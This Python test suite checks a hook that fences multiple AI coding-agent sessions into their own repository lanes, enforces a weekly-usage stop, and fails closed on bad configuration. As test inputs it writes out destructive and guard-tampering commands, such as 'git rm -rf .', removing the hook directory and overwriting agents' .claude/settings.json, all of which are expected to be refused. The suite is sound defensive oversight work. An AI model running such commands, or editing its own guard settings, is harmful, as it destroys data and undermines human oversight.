    r = subprocess.run(["/bin/sh", "-c", out], input=json.dumps(settings_write), capture_output=True, text=True,
                       env=clean_env(HOME=SB, CLAUDE_PROJECT_DIR=os.path.join(SB, "indexer")), timeout=60)
    record("print-command: the managed command fences a session in a lane", r.returncode == 2 and "[FENCE_FILES]" in r.stderr, r.stderr)
    r = subprocess.run(["/bin/sh", "-c", out], input=json.dumps(settings_write), capture_output=True, text=True,
                       env=clean_env(HOME=SB, CLAUDE_PROJECT_DIR=os.path.join(SB, "nowhere")), timeout=60)
    record("print-command: the managed command passes a session in no lane", r.returncode == 0, r.stderr)


def daemons():
    """Two one-repository rooms that live under one parent folder (daemons/). Two lanes, never one on daemons/ itself: a lane
    matches by prefix, so a lane on the parent would let each write the other's repository."""
    names = tuple(n for n in AGENTS if n.startswith("daemon_"))
    record("daemons: both are agents in the config", len(names) == 2, str(sorted(AGENTS)))
    record("daemons: no agent has a lane on daemons/ itself", all(repo.rstrip("/") != "daemons" for repo in AGENTS.values()), str(AGENTS))
    for a in names:
        record("daemons: %s's lane is its own folder under daemons/" % a, AGENTS[a].startswith("daemons/") and AGENTS[a].count("/") == 1, AGENTS[a])
        W("own repo allowed", a, P(AGENTS[a] + "/notes.md"), 0)
        W("own repo, a new nested file", a, P(AGENTS[a] + "/src/new.py"), 0)
        W("own CLAUDE.md is writable (own repo lane)", a, P(AGENTS[a] + "/CLAUDE.md"), 0)
        W("own settings.json refused", a, P(AGENTS[a] + "/.claude/settings.json"), 2, "FENCE_FILES")
        W("a new file directly in daemons/ refused", a, P("daemons/stray.md"), 2, "OUT_OF_LANE")
        B("a new directory directly in daemons/ refused", a, "mkdir %s" % P("daemons/stray_dir"), 2, "OUT_OF_LANE")
        for b in names:
            if b == a:
                continue
            for tool in ("Write", "Edit", "MultiEdit"):
                W("refused a write into the other daemon's repo", a, P(AGENTS[b] + "/notes.md"), 2, "OUT_OF_LANE", tool=tool)
            W("refused a new file in the other daemon's repo", a, P(AGENTS[b] + "/src/new.py"), 2, "OUT_OF_LANE")
            B("refused a bash redirect into the other daemon's tree", a, "echo x > %s" % P(AGENTS[b] + "/x.md"), 2, "OUT_OF_LANE")
            B("refused bash rm in the other daemon's tree", a, "rm %s" % P(AGENTS[b] + "/notes.md"), 2, "OUT_OF_LANE")
            B("refused bash mv of the other daemon's file", a, "mv %s %s" % (P(AGENTS[b] + "/notes.md"), P(AGENTS[a] + "/taken.md")), 2, "OUT_OF_LANE")
            W("refused the other daemon's CLAUDE.md", a, P(AGENTS[b] + "/CLAUDE.md"), 2, "OUT_OF_LANE")
        # nobody else gets into a daemon's repo either, the planner included (v17.5: no exception)
        W("another agent refused a write into the daemon's repo", "indexer", P(AGENTS[a] + "/notes.md"), 2, "OUT_OF_LANE")
        W("planner refused the daemon's CLAUDE.md", "planner", P(AGENTS[a] + "/CLAUDE.md"), 2, "OUT_OF_LANE")
        W("planner refused the daemon's settings.json", "planner", P(AGENTS[a] + "/.claude/settings.json"), 2, "FENCE_FILES")
        W("planner refused the daemon's source files", "planner", P(AGENTS[a] + "/notes.md"), 2, "OUT_OF_LANE")
        W("a letter to the daemon's mailbox, named for its stem", "indexer", P("correspondence/%s/2027-01-15-indexer-new-letter.md" % a), 0)
        W("the daemon's own mailbox, named for its stem", a, P("correspondence/%s/a-new-letter.md" % a), 0)


def usage_gate():
    """The weekly-usage gate. Every case sets the meter (and, through its own factory.toml, the threshold), drives the
    real hook with a fixed clock (--now), and restores the below-threshold baseline afterwards."""
    fut, baseline = NOW + 86400, {"used_percentage": 10, "resets_at": NOW + 86400, "observed_at": NOW - 30}
    gate_config = os.path.join(SB, "gate_threshold.toml")

    def meter(used, resets=fut, observed=NOW - 30):
        return {"used_percentage": used, "resets_at": resets, "observed_at": observed}

    def go(name, m, agent, tool, tool_input, code, threshold="87", has=None, rule="USAGE_GATE", now=NOW, config=None):
        set_meter(ROOT, m)
        if config is None:
            config = write_config(gate_config, threshold=threshold)
        try:
            payload = {"tool_name": tool, "tool_input": tool_input, "cwd": ROOT, "scratchpad_dir": SCRATCH}
            got, err = drive(agent, payload, extra=["--now", str(now)], config=config)
            first = err.splitlines()[0] if err else ""
            ok = got == code and (code == 0 or ("[%s]" % rule in first and all(t in err for t in (has or []))))
            record("usage: %s [%s %s]" % (name, agent, tool), ok, "exit %s want %s; %s" % (got, code, err))
        finally:
            set_meter(ROOT, baseline)

    own = lambda a: P(AGENTS[a] + "/notes.md")
    stopped = "Factory stopped at %d%% weekly usage. Write nothing else. File one letter to `planner/` saying what you were doing and what is uncommitted, then end your turn."
    for a in AGENTS:
        go("below the threshold allows", meter(86.9), a, "Write", {"file_path": own(a)}, 0)
        go("at the threshold refuses, with the instructed text", meter(87), a, "Write", {"file_path": own(a)}, 2,
           has=[(stopped % 87).replace("`planner/`", "`%s/`" % OWNER_BOX)])   # v19.3: gate.escalate_to is the owner
        go("above the threshold refuses", meter(99.9), a, "Edit", {"file_path": own(a)}, 2, has=["99%"])
        # v17.3 (K4) changed this case: the agent's own mailbox (the millwright's is issues; its stem is an old name)
        go("a letter is still allowed while gated", meter(95), a, "Write", {"file_path": P("correspondence/%s/stopped_note.md" % BOX[a])}, 0)
    go("a letter to another mailbox is still allowed", meter(95), "indexer", "Write", {"file_path": P("correspondence/planner/2027-01-15-indexer-stopped-note.md")}, 0)
    go("a letter by bash redirect is still allowed", meter(95), "readers", "Bash", {"command": "echo hi > %s" % P("correspondence/planner/2027-01-15-readers-by-bash.md")}, 0)
    go("a letter by cp is still allowed", meter(95), "readers", "Bash", {"command": "cp %s %s" % (own("readers"), P("correspondence/planner/2027-01-15-readers-by-cp.md"))}, 0)

    # while gated, everything that is not a brand-new letter is refused, whichever lane would have allowed it
    g = meter(95)
    for label, tool, inp in (
            ("overwriting an existing letter", "Write", {"file_path": P("correspondence/indexer/letter.md")}),
            ("editing an existing letter", "Edit", {"file_path": P("correspondence/indexer/letter.md")}),
            ("a letter in a nested directory", "Write", {"file_path": P("correspondence/indexer/pkg/new.md")}),
            ("a non-markdown file in a mailbox", "Write", {"file_path": P("correspondence/indexer/new.txt")}),
            ("a file below handled/", "Write", {"file_path": P("correspondence/indexer/handled/new.md")}),
            ("a broadcast", "Write", {"file_path": P("correspondence/everybody/new.md")}),
            ("an existing broadcast edited in place", "Edit", {"file_path": P("correspondence/everybody/note.md")}),
            ("the scratchpad", "Write", {"file_path": os.path.join(SCRATCH, "s.txt")}),
            ("system temp", "Write", {"file_path": os.path.join(TMP, "t.txt")}),
            ("a new file in the own repo", "Write", {"file_path": P("indexer/sub/new.md")}),
            ("a notebook", "NotebookEdit", {"notebook_path": P("indexer/n.ipynb")}),
            ("bash write to the own repo", "Bash", {"command": "echo hi > %s" % P("indexer/b.md")}),
            ("bash rm of the own letter", "Bash", {"command": "rm %s" % P("correspondence/indexer/letter.md")}),
            ("bash mv to handled", "Bash", {"command": "mv %s %s" % (P("correspondence/indexer/letter.md"), P("correspondence/indexer/handled/letter.md"))}),
            ("bash write to /dev/null stays harmless", None, None)):
        if tool is None:
            go(label, g, "indexer", "Bash", {"command": "echo hi > /dev/null"}, 0)
        else:
            go("refuses " + label, g, "indexer", tool, inp, 2)
    go("refuses the planner writing another agent's settings", g, "planner", "Write", {"file_path": P("indexer/.claude/settings.json")}, 2)
    go("refuses the planner writing the fence files", g, "planner", "Write", {"file_path": P(HOOK_DIR + "/usage/x")}, 2)
    go("refuses the planner's own repo", g, "planner", "Write", {"file_path": P("planner/work/x.md")}, 2)
    go("refuses a crew like its room", g, "indexer", "Write", {"file_path": own("indexer")}, 2)
    go("refuses the vault agent's any-mailbox lane for an edit", g, VAULT, "Edit", {"file_path": P("correspondence/indexer/letter.md")}, 2)

    # reads are never judged, gated or not, even with no meter at all
    for m in (g, None, "garbage"):
        go("a Read passes", m, "indexer", "Read", {"file_path": own("indexer")}, 0)
        go("a read-only bash command passes", m, "indexer", "Bash", {"command": "ls -l %s" % P("indexer")}, 0)
        go("grep passes", m, "planner", "Bash", {"command": "grep -r x %s" % P("indexer")}, 0)

    # the clock: a reading of a window that has reset no longer gates
    go("just reset: resets_at one second ago allows", meter(95, resets=NOW - 1), "indexer", "Write", {"file_path": own("indexer")}, 0)
    go("just reset: resets_at exactly now allows", meter(95, resets=NOW), "indexer", "Write", {"file_path": own("indexer")}, 0)
    go("not yet reset: one second left refuses", meter(95, resets=NOW + 1), "indexer", "Write", {"file_path": own("indexer")}, 2)
    go("a fresh reading below the threshold lifts the gate", meter(40, observed=NOW), "indexer", "Write", {"file_path": own("indexer")}, 0)

    # stale readings
    old = NOW - 3 * 86400
    go("stale and below the threshold allows", meter(50, observed=old), "indexer", "Write", {"file_path": own("indexer")}, 0)
    go("stale and at the threshold, window not reset, still refuses", meter(90, observed=old), "indexer", "Write", {"file_path": own("indexer")}, 2)

    # missing: fail closed, but the letter that reports it can still be filed
    miss = {"has": ["usage meter is missing"]}
    go("no meter file refuses", None, "indexer", "Write", {"file_path": own("indexer")}, 2, **miss)
    go("no meter file refuses bash writes", None, "indexer", "Bash", {"command": "echo hi > %s" % P("indexer/b.md")}, 2, **miss)
    go("no meter file still allows a letter", None, "indexer", "Write", {"file_path": P("correspondence/planner/2027-01-15-indexer-no-meter.md")}, 0)
    go("no meter file, planner text names the owner's mailbox", None, "planner", "Write", {"file_path": own("planner")}, 2, has=["`%s/`" % OWNER_BOX])

    # malformed meters
    bad = (("garbage", "\x00not json{"), ("empty", ""), ("json array", "[]"), ("json null", "null"), ("json number", "5"),
           ("missing used_percentage", {"resets_at": fut, "observed_at": NOW}), ("missing resets_at", {"used_percentage": 5, "observed_at": NOW}),
           ("missing observed_at", {"used_percentage": 5, "resets_at": fut}),
           ("used as text", meter("5")), ("used as bool", meter(True)), ("used null", meter(None)), ("used negative", meter(-1)),
           ("used over 100", meter(100.5)), ("used NaN", '{"used_percentage": NaN, "resets_at": %d, "observed_at": %d}' % (fut, NOW)),
           ("used infinity", '{"used_percentage": Infinity, "resets_at": %d, "observed_at": %d}' % (fut, NOW)),
           ("resets_at as text", meter(5, resets="soon")), ("resets_at zero", meter(5, resets=0)), ("resets_at negative", meter(5, resets=-5)),
           ("observed_at as text", meter(5, observed="now")), ("observed_at zero", meter(5, observed=0)), ("nested object", {"seven_day": meter(5)}))
    for label, m in bad:
        go("malformed (%s) refuses" % label, m, "indexer", "Write", {"file_path": own("indexer")}, 2, has=["usage meter is malformed"])
    go("malformed meter still allows a letter", "\x00not json{", "indexer", "Write", {"file_path": P("correspondence/planner/2027-01-15-indexer-malformed.md")}, 0)
    # a meter file that is a directory, or unreadable, is malformed, not a crash
    d = os.path.join(ROOT, USAGE, "meter.json")
    os.remove(d)
    os.mkdir(d)
    got, err = drive("indexer", {"tool_name": "Write", "tool_input": {"file_path": own("indexer")}, "cwd": ROOT}, extra=["--now", str(NOW)])
    record("usage: a meter that is a directory refuses, not a crash", got == 2 and "[USAGE_GATE]" in err, err)
    os.rmdir(d)
    set_meter(ROOT, baseline)

    # the threshold is the owner's setting, gate.threshold in factory.toml (a TOML literal here)
    w = lambda name, m, t, code, **kw: go(name, m, "indexer", "Write", {"file_path": own("indexer")}, code, threshold=t, **kw)
    w("default is 87: 86 allows with no threshold set", meter(86), None, 0)
    w("default is 87: 87 refuses with no threshold set", meter(87), None, 2)
    w("a lower threshold takes effect", meter(60), "50", 2, has=["60%"])
    w("a higher threshold takes effect", meter(95), "97", 0)
    w("threshold 1 gates at once (the live check)", meter(5), "1", 2)
    w("a float threshold", meter(60), "50.0", 2)
    w("threshold 100 gates only at 100", meter(100), "100", 2)
    w("threshold 100 allows 99", meter(99), "100", 0)
    for label, t in (("empty string", '""'), ("text", '"ninety"'), ("numeric text", '"50"'), ("zero", "0"), ("negative", "-5"),
                     ("over 100", "150"), ("NaN", "nan"), ("infinity", "inf"), ("boolean", "true"), ("array", "[50]")):
        w("a %s threshold falls back to 87: 86 allows" % label, meter(86), t, 0)
        w("a %s threshold falls back to 87: 88 refuses" % label, meter(88), t, 2)

    # a fence whose gate module is missing refuses writes (fail closed) and still lets reads through
    c = clone("no_usage_gate")
    os.remove(os.path.join(c, "kit", "hooks", "usage_gate", "usage_gate.py"))
    h = os.path.join(c, "kit", "hooks", "write_fence", "hook.py")
    got, err = drive("indexer", {"tool_name": "Write", "tool_input": {"file_path": own("indexer")}, "cwd": ROOT}, hook=h)
    record("usage: missing gate module refuses a write", got == 2 and "FAIL_CLOSED" in err, err)
    got, err = drive("indexer", {"tool_name": "Read", "tool_input": {"file_path": own("indexer")}, "cwd": ROOT}, hook=h)
    record("usage: missing gate module still lets a read through", got == 0, err)
    # a config with no [gate] table takes the defaults: a meter at <tools_dir>/usage/meter.json, absent here, so writes stop
    no_gate = write_config(os.path.join(SB, "no_gate.toml"), gate=False)
    got, err = drive("indexer", {"tool_name": "Write", "tool_input": {"file_path": own("indexer")}, "cwd": ROOT}, extra=["--now", str(NOW)], config=no_gate)
    record("usage: no [gate] table uses the default meter path, absent, and refuses", got == 2 and "[USAGE_GATE]" in err and "_tools/usage/meter.json" in err, err)
    got, err = drive("indexer", {"tool_name": "Read", "tool_input": {"file_path": own("indexer")}, "cwd": ROOT}, config=no_gate)
    record("usage: no [gate] table still lets a read through", got == 0, err)

    # the wrapper Claude Code runs, with the meter removed from the wrapper's root
    set_meter(SB, None)
    d = wrapper_clone("gate_wrapper")
    got, err = through_wrapper(d, {"tool_name": "Write", "tool_input": {"file_path": os.path.join(SB, "x", "f.txt")}, "cwd": SB})
    record("usage: wrapper refuses a write with no meter", got == 2 and "[USAGE_GATE]" in err, err)
    got, err = through_wrapper(d, {"tool_name": "Read", "tool_input": {"file_path": "/etc/hostname"}, "cwd": SB})
    record("usage: wrapper lets a read through with no meter", got == 0, err)
    set_meter(SB, baseline)

    statusline_and_status()


def statusline_and_status():
    """The meter's writer and the planner's reader, against a temporary meter file."""
    script = os.path.join(KIT_HOOKS, "usage_gate", "statusline_meter.py")
    status = os.path.join(KIT_HOOKS, "usage_gate", "meter_status.py")
    target = os.path.join(SB, "statusline_meter.json")

    def run(doc, raw=None, file=target, env=None):
        env = env or clean_env(FACTORY_METER_FILE=file)
        r = subprocess.run([sys.executable, script], input=raw if raw is not None else json.dumps(doc), capture_output=True, text=True, env=env, timeout=60)
        return r

    def stored(file=target):
        try:
            return json.load(open(file))
        except (OSError, ValueError):
            return None

    def reading(used, resets):
        return {"rate_limits": {"seven_day": {"used_percentage": used, "resets_at": resets}}, "model": {"id": "x"}}

    fut = NOW + 86400
    r = run(reading(42.5, fut))
    m = stored()
    record("statusline: writes the reading", r.returncode == 0 and m and m["used_percentage"] == 42.5 and m["resets_at"] == fut
           and isinstance(m["observed_at"], (int, float)) and m["observed_at"] > 1_700_000_000, r.stderr + r.stdout)
    record("statusline: prints a short status line", r.stdout.strip() == "week 42%", r.stdout)
    record("statusline: leaves no temp file behind", [f for f in os.listdir(SB) if f.startswith(".meter.")] == [])
    os.remove(target)
    for label, doc, raw in (("no rate_limits", {"model": {}}, None), ("rate_limits without seven_day", {"rate_limits": {"five_hour": {}}}, None),
                            ("seven_day not an object", {"rate_limits": {"seven_day": 5}}, None), ("used as text", reading("5", fut), None),
                            ("used over 100", reading(150, fut), None), ("used a bool", reading(True, fut), None),
                            ("resets_at missing", {"rate_limits": {"seven_day": {"used_percentage": 5}}}, None), ("garbage stdin", None, "\x00{{{"),
                            ("empty stdin", None, ""), ("json array", [1], None), ("json null", None, "null")):
        r = run(doc, raw)
        record("statusline: %s writes nothing and exits 0" % label, r.returncode == 0 and stored() is None and "Traceback" not in r.stderr, r.stderr + r.stdout)
    # an unwritable target is not an error to the session
    r = run(reading(5, fut), file="/proc/forbidden/meter.json")
    record("statusline: an unwritable target still exits 0 with no traceback", r.returncode == 0 and "Traceback" not in r.stderr, r.stderr)
    # merging: a stale lower reading of the same window cannot lift a gate that was just set
    run(reading(90, fut))
    run(reading(70, fut))
    record("statusline: a lower reading of the same window is ignored while the higher one is fresh", stored() and stored()["used_percentage"] == 90, str(stored()))
    run(reading(95, fut))
    record("statusline: a higher reading replaces", stored()["used_percentage"] == 95, str(stored()))
    old = dict(stored(), observed_at=NOW - 10_000_000)    # v19.6 (K1): only the top-level copy aged; limits is what is read
    json.dump(old, open(target, "w"))
    run(reading(40, fut))
    record("statusline: the window under limits decides, not its top-level copy", stored()["used_percentage"] == 95, str(stored()))
    old = dict(stored(), observed_at=NOW - 10_000_000)
    old["limits"]["seven_day"]["observed_at"] = NOW - 10_000_000
    json.dump(old, open(target, "w"))
    run(reading(40, fut))
    record("statusline: a lower reading replaces once the higher one is old", stored()["used_percentage"] == 40, str(stored()))
    run(reading(95, fut))
    run(reading(10, fut + 7 * 86400))
    record("statusline: a new window replaces at once", stored()["used_percentage"] == 10 and stored()["resets_at"] == fut + 7 * 86400, str(stored()))
    run(reading(99, fut))
    record("statusline: a reading of an older window is ignored", stored()["used_percentage"] == 10, str(stored()))
    json.dump({"garbage": 1}, open(target, "w"))
    run(reading(33, fut))
    record("statusline: a malformed existing meter is replaced", stored()["used_percentage"] == 33, str(stored()))
    # without the test override the meter goes to the factory's gate.meter_file, from FACTORY_TOML
    sl_root = os.path.join(SB, "statusline_root")
    os.makedirs(sl_root)
    sl_cfg = write_config(os.path.join(sl_root, "factory.toml"), root=sl_root)
    r = run(reading(21, fut), env=clean_env(FACTORY_TOML=sl_cfg))
    record("statusline: with no override it writes gate.meter_file from factory.toml",
           r.stdout.strip() == "week 21%" and stored(os.path.join(sl_root, USAGE, "meter.json")) is not None, r.stdout + r.stderr)
    r = run(reading(21, fut), env=clean_env(FACTORY_TOML=os.path.join(SB, "missing.toml")))
    record("statusline: a missing factory.toml prints ?? and exits 0", r.returncode == 0 and r.stdout.strip() == "week ??" and "Traceback" not in r.stderr, r.stdout + r.stderr)

    def st(m, t="87", now=NOW, root=os.path.join(SB, "status_root"), config=None):
        os.makedirs(root, exist_ok=True)
        set_meter(root, m)
        config = config or write_config(os.path.join(root, "factory.toml"), root=root, threshold=t)
        r = subprocess.run([sys.executable, status, "--config", config, "--now", str(now)], capture_output=True, text=True, env=clean_env(), timeout=60)
        return r.returncode, r.stdout

    mm = lambda used, resets=fut: {"used_percentage": used, "resets_at": resets, "observed_at": NOW - 5}
    code, out = st(mm(10))
    record("status: well below the threshold goes", code == 0 and out.startswith("OK ") and "routing=go" in out, out)
    code, out = st(mm(81.9))
    record("status: just under threshold minus 5 goes", code == 0, out)
    code, out = st(mm(82))
    record("status: threshold minus 5 holds routing", code == 3 and "routing=HOLD" in out and out.startswith("OK "), out)
    code, out = st(mm(87))
    record("status: at the threshold is gated and holds", code == 3 and out.startswith("GATED "), out)
    code, out = st(mm(95, resets=NOW - 1))
    record("status: a reset window goes", code == 0, out)
    code, out = st(mm(60), "50")
    record("status: reads the owner's threshold (50 holds at 45 and over)", code == 3 and out.startswith("GATED "), out)
    code, out = st(None)
    record("status: no meter holds", code == 3 and out.startswith("MISSING "), out)
    code, out = st("garbage")
    record("status: a malformed meter holds", code == 3 and out.startswith("MALFORMED "), out)
    code, out = st(mm(10), config=os.path.join(SB, "missing.toml"))
    record("status: a missing factory.toml holds", code == 3 and out.startswith("CONFIG "), out)


def also_dirs():
    """A second directory an agent owns (also_dirs). The toy roster gives builders the site/ directory."""
    owner, orch = "builders", "planner"

    def X(name, agent, target, code, rule=None, config=CONFIG):
        payload = {"tool_name": "Write", "tool_input": {"file_path": P(target), "content": "y"}, "cwd": ROOT, "scratchpad_dir": SCRATCH}
        got, err = drive(agent, payload, config=config)
        first = err.splitlines()[0] if err else ""
        ok = got == code and (code != 2 or rule is None or "[%s]" % rule in first)
        record("also_dirs: %s [%s]" % (name, agent), ok, "exit %s want %s; %s" % (got, code, err))

    X("owner writes the second directory", owner, "site/SPEC.md", 0)
    X("owner writes a new directory in it", owner, "site/src/app.py", 0)
    X("owner still writes its first directory", owner, AGENTS[owner] + "/notes.md", 0)
    X("a name that only shares the prefix is refused", owner, "site_x/f.md", 2, "OUT_OF_LANE")
    for other in AGENTS:
        if other not in (owner, orch):
            X("another agent may not write the second directory", other, "site/SPEC.md", 2, "OUT_OF_LANE")
    X("the planner may not write its code", orch, "site/src/x.py", 2, "OUT_OF_LANE")
    X("the planner may not edit its settings (v17.5)", orch, "site/.claude/settings.json", 2, "FENCE_FILES")
    X("the planner may not edit its CLAUDE.md (v17.5)", orch, "site/CLAUDE.md", 2, "OUT_OF_LANE")
    X("the owner may not write another agent's repository", owner, AGENTS["indexer"] + "/notes.md", 2, "OUT_OF_LANE")
    # without also_dirs the second directory is nobody's
    plain = write_config(os.path.join(SB, "no_also_dirs.toml"), agents={"builders": []})
    X("without also_dirs the owner may not write it", owner, "site/SPEC.md", 2, "OUT_OF_LANE", config=plain)
    # the message names the second directory, so a refused write says where the lane is
    got, err = drive(owner, {"tool_name": "Write", "tool_input": {"file_path": P("site_x/f.md"), "content": "y"}, "cwd": ROOT,
                             "scratchpad_dir": SCRATCH})
    record("also_dirs: the refusal names the second directory", got == 2 and os.path.join(ROOT, "site") in err, err)
    # a malformed also_dirs is refused when the config is read
    bad = os.path.join(SB, "also_dirs_bad.toml")
    for label, value in (("a string", '"site"'), ("an empty entry", '[""]'), ("a number", "[5]"), ("an object", '{a = "b"}')):
        write_config(bad, agents={"builders": ["also_dirs = %s" % value]})
        got, err = drive("indexer", {"tool_name": "Write", "tool_input": {"file_path": P(AGENTS["indexer"] + "/notes.md"), "content": "y"},
                                     "cwd": ROOT, "scratchpad_dir": SCRATCH}, config=bad)
        record("also_dirs: malformed (%s) fails closed" % label, got == 2 and "FAIL_CLOSED" in err, err)


def git_rm():
    """git rm's operands are deletes the fence judges one by one (OPEN Q3, closed before M8), and deleting a folder
    judges the protected files inside it, whatever deletes it."""
    a, d = "indexer", P(AGENTS["indexer"])
    touch(AGENTS["indexer"] + "/sub/.claude/settings.local.json", "{}")
    touch(AGENTS["indexer"] + "/src/mod.py")
    B("git rm of a settings file refused", a, "git rm .claude/settings.json", 2, "FENCE_FILES", cwd=d)
    B("git rm --cached of a settings file refused", a, "git rm --cached .claude/settings.json", 2, "FENCE_FILES", cwd=d)
    B("git rm -r of the folder holding one refused", a, "git rm -r .claude", 2, "FENCE_FILES", cwd=d)
    B("git rm -r of a folder holding one deeper refused", a, "git rm -r -q -- sub", 2, "FENCE_FILES", cwd=d)
    B("git rm -rf on the repository itself refused", a, "git rm -rf .", 2, "FENCE_FILES", cwd=d)
    B("git -C <repo> rm of a settings file refused", a, "git -C %s rm .claude/settings.local.json" % d, 2, "FENCE_FILES")
    B("git rm of an ordinary file in the own lane allowed", a, "git rm notes.md", 0, cwd=d)
    B("git rm -r of an ordinary folder in the own lane allowed", a, "git rm -r src", 0, cwd=d)
    B("git rm --cached of an ordinary file allowed", a, "git rm --cached notes.md", 0, cwd=d)
    B("git rm of another repo's file refused", a, "git rm ../inspector/notes.md", 2, "OUT_OF_LANE", cwd=d)
    B("git rm of a pathspec glob refused", a, "git rm '*.json'", 2, "UNRESOLVED", cwd=d)
    B("git rm of pathspec magic refused", a, "git rm ':(glob)**/settings.json'", 2, "UNRESOLVED", cwd=d)
    B("git rm --pathspec-from-file refused", a, "git rm --pathspec-from-file=list.txt", 2, "UNRESOLVED", cwd=d)
    B("git rm -n changes nothing on disk: allowed", a, "git rm -n .claude/settings.json", 0, cwd=d)
    B("plain rm -r of a folder holding a settings file refused", a, "rm -r %s" % P(AGENTS["indexer"] + "/sub"), 2, "FENCE_FILES")
    B("plain rm -r of an ordinary folder allowed", a, "rm -r %s" % P(AGENTS["indexer"] + "/src"), 0)
    B("rm of a link to a folder removes only the link: allowed", a, "rm %s" % P(AGENTS["indexer"] + "/link_to_tmp"), 0)
    o = "planner"
    B("the planner still may not remove another agent's .claude folder (its settings file, v17.5)", o,
      "rm -r %s" % P(AGENTS["readers"] + "/.claude"), 2, "FENCE_FILES")
    B("the planner may not edit another agent's settings (v17.5)", o, "echo {} > %s" % P(AGENTS["readers"] + "/.claude/settings.json"), 2, "FENCE_FILES")
    B("the planner may not remove a folder holding its own settings", o, "rm -r %s" % P(AGENTS["planner"]), 2)
    B("a folder holding the hook directory refused", "vault", "rm -r %s" % P("_tools"), 2)


def managed():
    """The fence as a managed-settings hook. One hook for every session on the machine, so the agent is found from the
    session itself (CLAUDE_PROJECT_DIR, else the project slug in transcript_path), never from --agent, and a session in no lane
    passes through untouched."""
    def M(name, project, target, code, rule=None, cwd=None, transcript=None, extra=None, config=CONFIG, set_project=True):
        payload = {"tool_name": "Write", "tool_input": {"file_path": P(target), "content": "y"}, "cwd": cwd or ROOT, "scratchpad_dir": SCRATCH}
        if transcript:
            payload["transcript_path"] = transcript
        env = clean_env(HOME=HOME)
        if set_project and project is not None:
            env["CLAUDE_PROJECT_DIR"] = project
        argv = [sys.executable, os.path.join(FENCE, "hook.py"), "--managed", "--config", config, "--tmp-dir", TMP] + (extra or [])
        r = subprocess.run(argv, input=json.dumps(payload), capture_output=True, text=True, env=env, timeout=60)
        first = r.stderr.splitlines()[0] if r.stderr else ""
        ok = r.returncode == code and (code != 2 or rule is None or "[%s]" % rule in first)
        record("managed: %s" % name, ok, "exit %s want %s; %s" % (r.returncode, code, r.stderr))

    g, i = AGENTS["indexer"], AGENTS["inspector"]
    M("the agent is found from the project directory: own repo allowed", P(g), g + "/notes.md", 0)
    M("the agent is found from the project directory: another repo refused", P(g), i + "/notes.md", 2, "OUT_OF_LANE")
    M("a project directory below the repo is still that agent", P(g + "/sub/deeper"), g + "/notes.md", 0)
    M("a project directory below the repo is refused out of lane", P(g + "/sub/deeper"), i + "/notes.md", 2, "OUT_OF_LANE")
    M("a working directory that drifted out of the repo does not change the agent", P(g), i + "/notes.md", 2, "OUT_OF_LANE", cwd=P(i))
    M("a working directory outside every repo does not unfence the agent", P(g), i + "/notes.md", 2, "OUT_OF_LANE", cwd=SB)
    M("the planner is found too", P(AGENTS["planner"]), AGENTS["planner"] + "/notes.md", 0)
    M("the planner has no privilege over other roots (v17.5)", P(AGENTS["planner"]), ROOTS + "/inspector.md", 2, "OUT_OF_LANE")
    M("a session in no lane passes through (the factory root, a design session)", ROOT, i + "/notes.md", 0)
    M("a session in no lane passes through (a directory elsewhere)", SB, i + "/notes.md", 0)
    M("a directory that only shares a repo's prefix is in no lane", P(g + "_other"), i + "/notes.md", 0)
    M("no project directory and no transcript is in no lane", None, i + "/notes.md", 0)
    M("a vault nested two levels down is found", P(AGENTS[VAULT] + "/sub"), i + "/notes.md", 2, "OUT_OF_LANE")
    M("its parent folder is in no lane", P("docs"), i + "/notes.md", 0)
    slug_g = P(g).replace("/", "-").replace("_", "-")
    M("without CLAUDE_PROJECT_DIR the project slug in transcript_path finds the agent: refused", None, i + "/notes.md", 2, "OUT_OF_LANE",
      transcript=os.path.join(HOME, ".claude", "projects", slug_g, "s.jsonl"))
    M("without CLAUDE_PROJECT_DIR the project slug in transcript_path finds the agent: allowed", None, g + "/notes.md", 0,
      transcript=os.path.join(HOME, ".claude", "projects", slug_g, "s.jsonl"))
    M("a transcript slug below the repo is still that agent", None, i + "/notes.md", 2, "OUT_OF_LANE",
      transcript=os.path.join(HOME, ".claude", "projects", slug_g + "-sub", "s.jsonl"))
    M("a transcript slug of an unrelated directory is in no lane", None, i + "/notes.md", 0,
      transcript=os.path.join(HOME, ".claude", "projects", "-somewhere-else", "s.jsonl"))
    M("CLAUDE_PROJECT_DIR wins over transcript_path", P(g), i + "/notes.md", 2, "OUT_OF_LANE",
      transcript=os.path.join(HOME, ".claude", "projects", "-somewhere-else", "s.jsonl"))
    # an agent's second directory (also_dirs) is found as that agent's
    M("a session in an also_dirs directory is that agent: own lane allowed", P("site"), "site/SPEC.md", 0)
    M("a session in an also_dirs directory is that agent: another repo refused", P("site"), i + "/notes.md", 2, "OUT_OF_LANE")
    # a broken config fails closed even for a session that would be in no lane: the fence cannot know that without it
    M("a missing factory.toml fails closed", SB, i + "/notes.md", 2, "FAIL_CLOSED", config=os.path.join(SB, "missing.toml"))
    # --strict, the dispatcher's call for a session under a registered root: one in no agent's lane writes nothing
    S = ["--strict"]
    M("strict: a session at the root in no lane is refused", ROOT, i + "/notes.md", 2, "NO_AGENT", extra=S)
    M("strict: even writing in its own folder", P("docs"), "docs/notes.md", 2, "NO_AGENT", extra=S)
    M("strict: even the temporary folder", ROOT, os.path.join(TMP, "x.md"), 2, "NO_AGENT", extra=S)
    M("strict: /dev/null still passes", ROOT, "/dev/null", 0, extra=S)
    M("strict: an agent's session is judged as always: allowed", P(g), g + "/notes.md", 0, extra=S)
    M("strict: an agent's session is judged as always: refused", P(g), i + "/notes.md", 2, "OUT_OF_LANE", extra=S)
    M("strict: no project directory and no transcript is refused", None, i + "/notes.md", 2, "NO_AGENT", extra=S)

    def strict(name, tool, tool_input, code, rule=None):
        env = clean_env(HOME=HOME, CLAUDE_PROJECT_DIR=ROOT)
        r = subprocess.run([sys.executable, os.path.join(FENCE, "hook.py"), "--managed", "--strict", "--config", CONFIG, "--tmp-dir", TMP],
                           input=json.dumps({"tool_name": tool, "tool_input": tool_input, "cwd": ROOT}),
                           capture_output=True, text=True, env=env, timeout=60)
        ok = r.returncode == code and (rule is None or "[%s]" % rule in r.stderr)
        record("managed: strict: %s" % name, ok, "exit %s want %s; %s" % (r.returncode, code, r.stderr))
    strict("Read passes", "Read", {"file_path": P(i + "/notes.md")}, 0)
    strict("a Bash read passes", "Bash", {"command": "ls %s && cat %s" % (P(i), P(i + "/notes.md"))}, 0)
    strict("a Bash write is refused", "Bash", {"command": "echo x > %s" % P("notes.md")}, 2, "NO_AGENT")
    strict("factory versions is refused to it too", "Bash", {"command": "factory versions back"}, 2, "OWNER_ONLY")
